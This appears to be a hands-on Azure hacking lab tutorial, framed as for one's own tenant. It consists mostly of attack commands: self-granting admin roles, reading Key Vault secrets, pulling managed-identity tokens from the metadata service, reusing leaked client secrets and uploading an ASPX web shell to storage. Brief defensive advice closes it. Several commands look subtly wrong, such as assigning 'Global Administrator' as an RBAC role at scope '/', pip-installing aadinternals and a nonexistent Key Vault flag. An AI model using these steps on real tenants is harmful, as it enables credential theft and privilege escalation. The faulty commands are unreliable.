# Azure Cloud Hacking — Lab

## Overview

Azure (Entra ID, Azure Resource Manager, Azure Key Vault) has its own attack surface distinct from AWS. All labs against your **own Azure tenant** (use a trial subscription).

---

## 1. Azure Enumeration

### Prerequisites

```bash
# Install Azure CLI and tools
curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash
pip install azure-identity azure-mgmt-*
pip install roadrecon aadinternals
```

### Enumerate Azure AD (Entra ID)

```bash
# Login
az login

# List tenants
az account list

# Switch to a specific subscription
az account set --subscription "SUBSCRIPTION_ID"

# List all resources
az resource list --output table

# List VMs
az vm list --output table

# List storage accounts
az storage account list --output table

# List key vaults
az keyvault list --output table
```

### RoadRecon — Entra ID enumeration

```bash
# Dump Azure AD data
roadrecon auth -u USER@DOMAIN -p PASSWORD
roadrecon gather

# View results
roadrecon gui
# Opens a web interface showing all users, groups, devices, applications, roles
```

---

## 2. Azure Role Abuse

### Check your roles

```bash
# Get current user information
az ad signed-in-user show

# List role assignments
az role assignment list --assignee USER_OBJECT_ID --output table

# List all custom roles
az role definition list --custom-role-only true --output table
```

### Privilege escalation vectors

```bash
# If you have Microsoft.Authorization/roleAssignments/write (User Access Admin):
# Grant yourself Global Admin
az role assignment create \
  --assignee USER_OBJECT_ID \
  --role "Global Administrator" \
  --scope /

# If you have Contributor on a VM, use Managed Identity
az vm show --name VM_NAME --resource-group RG --query identity

# Use the VM's managed identity to get tokens
az account get-access-token --resource https://graph.microsoft.com
```

---

## 3. Azure Key Vault Abuse

### List and read secrets

```bash
# List key vaults
az keyvault list --output table

# List secrets in a vault
az keyvault secret list --vault-name VAULT_NAME --output table

# Read a secret
az keyvault secret show --vault-name VAULT_NAME --name SECRET_NAME --query value

# List keys
az keyvault key list --vault-name VAULT_NAME --output table
```

### Key Vault access policies

```bash
# Check who can access
az keyvault show --name VAULT_NAME --query properties.accessPolicies

# If you have Contributor on the Key Vault but not secrets access:
# Add yourself to access policies
az keyvault set-policy \
  --name VAULT_NAME \
  --upn-object-id USER@DOMAIN \
  --secret-permissions get list
```

---

## 4. Azure Automation Account Abuse

```bash
# List automation accounts
az automation account list --output table

# List runbooks
az automation runbook list --automation-account-name AA_NAME \
  --resource-group RG --output table

# Get runbook content
az automation runbook show --automation-account-name AA_NAME \
  --resource-group RG --name RUNBOOK_NAME

# Automation Accounts often have Managed Identity with high privileges
# Execute arbitrary PowerShell:
Get-AzResourceGroup
Get-AzRoleAssignment
```

---

## 5. Azure Managed Identity Abuse

Every Azure resource can have a Managed Identity — essentially a service principal with assigned roles.

```bash
# From a VM with Managed Identity
# Get access token
curl "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
  -H "Metadata: true"

# Use the token
TOKEN=$(curl -s "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" -H "Metadata: true" | jq -r .access_token)

# List resources with this token
curl -H "Authorization: Bearer $TOKEN" \
  https://management.azure.com/subscriptions?api-version=2020-01-01
```

---

## 6. Azure AD Application Abuse

Applications in Azure AD can have delegated permissions and client secrets.

```bash
# List applications
az ad app list --output table

# Get app details (including client secrets — hidden by default)
az ad app show --id APP_ID

# Check for apps with high privileges
# Apps with Application permissions (not Delegated) can act without a user

# If you find a client secret exposed in source code:
az login --service-principal -u APP_ID -p CLIENT_SECRET --tenant TENANT_ID
# Now you have whatever permissions the app has
```

---

## 7. Azure Storage Account Abuse

```bash
# List storage accounts
az storage account list --output table

# List containers
az storage container list --account-name STORAGE_ACCOUNT

# Check anonymous access
az storage container list --account-name STORAGE_ACCOUNT \
  --include-deleted --query "[?publicAccess!=null]"

# Upload to a container
az storage blob upload \
  --account-name STORAGE_ACCOUNT \
  --container-name CONTAINER \
  --name backdoor.aspx \
  --file shell.aspx
```

---

## 8. Full Lab Script

```bash
#!/bin/bash
# Azure hacking lab — run against your own tenant

echo "========================================="
echo "Azure Security Lab"
echo "========================================="

# 1. Check authentication
echo ""
echo "[1] Checking Azure login..."
az account show 2>/dev/null || (echo "  Not logged in. Run: az login" && exit 1)

# 2. Tenant info
echo ""
echo "[2] Tenant info:"
az account list --output table

# 3. Entra ID users (if permissions allow)
echo ""
echo "[3] Entra ID users:"
az ad user list --output table 2>/dev/null | head -10

# 4. Role assignments
echo ""
echo "[4] Your role assignments:"
USER_ID=$(az ad signed-in-user show --query id -o tsv 2>/dev/null)
az role assignment list --assignee $USER_ID --output table 2>/dev/null

# 5. Resources
echo ""
echo "[5] Resources by type:"
echo "  VMs:    $(az vm list --query 'length([])' -o tsv 2>/dev/null)"
echo "  Storage: $(az storage account list --query 'length([])' -o tsv 2>/dev/null)"
echo "  Key Vaults: $(az keyvault list --query 'length([])' -o tsv 2>/dev/null)"

# 6. RBAC for all resources
echo ""
echo "[6] Resources with wide-open RBAC:"
az role assignment list --query "[?roleDefinitionName=='Contributor' || roleDefinitionName=='Owner']" 2>/dev/null | jq -r '.[].scope' | head -10

# 7. Check for privileged apps
echo ""
echo "[7] Apps with Application permissions:"
az ad app list --query "[?passwordCredentials!=null || keyCredentials!=null].displayName" 2>/dev/null

echo ""
echo "[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `az cli` | Azure Resource Manager interaction |
| `RoadRecon` | Entra ID enumeration (users, groups, devices) |
| `MicroBurst` | Azure exploitation toolkit |
| `Stormspotter` | Azure attack path visualization |
| `AzureHound` | BloodHound for Azure AD |

---

## Defense Notes

- **Use Privileged Identity Management (PIM)** — JIT role activation, no permanent admin
- **Managed Identity for services** — no service principal secrets to leak
- **Azure Policy** — enforce least privilege, deny public storage
- **Key Vault firewall** — restrict network access
- **Diagnostic settings** — send all logs to Log Analytics / Sentinel
- **Conditional Access** — block untrusted locations, require MFA
- After this lab: run RoadRecon against your own tenant and see your attack surface
